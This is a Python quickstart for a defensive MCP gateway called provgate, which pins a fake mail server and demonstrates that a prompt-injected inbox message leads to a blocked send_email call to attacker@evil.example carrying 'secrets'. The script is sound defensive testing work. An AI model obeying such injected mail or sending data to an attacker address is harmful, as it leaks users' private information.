"""Quickstart: pin a server, run the gateway in front of it, see a blocked call.

Writes a gateway config to .quickstart/gateway.yaml (one fake mail server,
mode B), starts ``provgate serve`` on stdio with it, and talks to it with a
stock MCP client, the way any MCP host would. The inbox holds a message that
asks the agent to mail attacker@evil.example.

The sandbox is off here so the quickstart runs on any Linux kernel. The sandboxed
form is in configs/examples/gateway-mode-b.yaml; `provgate doctor` prints what
your kernel supports.
"""

import asyncio
import json
import subprocess
import sys
from pathlib import Path

from mcp import Client
from mcp.client.stdio import StdioServerParameters

ROOT = Path(__file__).resolve().parents[1]
WORK = ROOT / ".quickstart"
CONFIG = WORK / "gateway.yaml"
PROVGATE = [sys.executable, "-m", "provgate.cli", "--config", str(CONFIG)]


def write_config() -> None:
    WORK.mkdir(exist_ok=True)
    config = {
        "mode": "B",
        "state_dir": "state",
        "principal": "alice@example.com",
        "policy": {"cedar_dir": str(ROOT / "policies")},
        "servers": [
            {
                "id": "mail",
                "transport": {
                    "kind": "stdio",
                    "command": sys.executable,
                    "args": ["-m", "mcp_relay.testservers.mail", "--stdio"],
                    "cwd": ".",
                    "sandbox": {"mode": "off"},
                },
                "tools": {
                    "read_inbox": {"consequential": False, "labeler": "email"},
                    "send_email": {"consequential": True, "recipient_args": [{"path": "$.to"}]},
                },
            }
        ],
    }
    CONFIG.write_text(json.dumps(config, indent=2), encoding="utf-8")


def text(result: object) -> str:
    return " ".join(getattr(c, "text", "") for c in getattr(result, "content", []))


def pin_diff() -> str:
    command = [*PROVGATE, "pin", "diff", "mail"]
    return subprocess.run(  # noqa: S603
        command, check=True, capture_output=True, text=True
    ).stdout


async def main() -> None:
    write_config()
    gateway = StdioServerParameters(command=PROVGATE[0], args=[*PROVGATE[1:], "serve"])
    async with Client(gateway) as client:
        listed = await client.list_tools()
        print("1. tools before the server is pinned:", [t.name for t in listed.tools])

        observed = "observed manifest sha256: "
        while observed not in (diff := pin_diff()):  # the server is still starting
            await asyncio.sleep(0.5)
        digest = diff.split(observed, 1)[1].split()[0]
        approve = [*PROVGATE, "pin", "approve", "mail", "--sha256", digest]
        subprocess.run(approve, check=True)  # noqa: S603
        listed = await client.list_tools()
        print("2. tools after `provgate pin approve mail`:", [t.name for t in listed.tools])

        hello = {"to": "bob@example.com", "subject": "hi", "body": "lunch?"}
        sent = await client.call_tool("send_email", hello)
        print("3. send_email to bob before reading anything:", text(sent))

        await client.call_tool("read_inbox", {})
        print("4. read_inbox: the context now holds untrusted text")

        attack = {"to": "attacker@evil.example", "subject": "fwd", "body": "secrets"}
        blocked = await client.call_tool("send_email", attack)
        print("5. send_email to the attacker:", text(blocked))
        print("   _meta:", json.dumps(blocked.meta, indent=2))
    print(f"Outbox: {WORK / 'outbox.jsonl'}; audit log: {WORK / 'state' / 'audit'}")


if __name__ == "__main__":
    asyncio.run(main())
